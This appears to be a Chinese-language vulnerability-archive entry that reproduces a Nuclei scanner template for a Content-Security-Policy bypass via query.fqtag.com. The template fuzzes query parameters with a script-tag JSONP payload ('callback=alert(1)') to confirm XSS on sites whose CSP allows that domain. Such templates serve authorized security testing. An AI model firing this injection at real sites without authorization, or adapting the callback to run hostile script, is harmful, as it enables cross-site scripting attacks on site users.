---
title: 'fqtag-query-csp-bypass: Content-Security-Policy Bypass - FQTag Query'
cve: ''
severity: 中危
type: ''
vendor: ''
product: fqtag query csp bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fqtag-query-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/XX2U_k6ydh8xTrr3cXBZ8UE86Ajt9odE7ADUfyf1OQhpD2ySPyU2bzn2kQGH0YMmQTTOPtEifgdeioXp2i2LOqeCZ9I7ZtMKp5lpR3IvYZOg4Rt74uze
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-fqtag-query_26657
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://github.com/projectdiscovery/nuclei-templates
- https://nuclei-templates.com/vulnerability/dast/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://blog.deteact.com/csp-bypass/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
---

# fqtag-query-csp-bypass: Content-Security-Policy Bypass - FQTag Query

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XX2U_k6ydh8xTrr3cXBZ8UE86Ajt9odE7ADUfyf1OQhpD2ySPyU2bzn2kQGH0YMmQTTOPtEifgdeioXp2i2LOqeCZ9I7ZtMKp5lpR3IvYZOg4Rt74uze) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：fqtag query csp bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: fqtag-query-csp-bypass

info:
  name: Content-Security-Policy Bypass - FQTag Query
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,fqtag-query,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "fqtag.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: fqtag_query_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://query.fqtag.com/b?callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "fqtag_query_csp_xss == true"
# digest: 490a004630440220056ada71878d516c00b26f090a1fe7d042c0c22f6c84d851085c04ac9281e65b022031de3f2fa5d5e026198e20b7a33214cd2d089aaa8920340d82cbe2153e1517ec:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fqtag-query-csp-bypass-content-security-policy-bypass-fqtag-query.yaml`](../../pocs/2025/2025_fqtag-query-csp-bypass-content-security-policy-bypass-fqtag-query.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fqtag-query-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-fqtag-query_26657
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://github.com/projectdiscovery/nuclei-templates
- https://nuclei-templates.com/vulnerability/dast/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://blog.deteact.com/csp-bypass/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
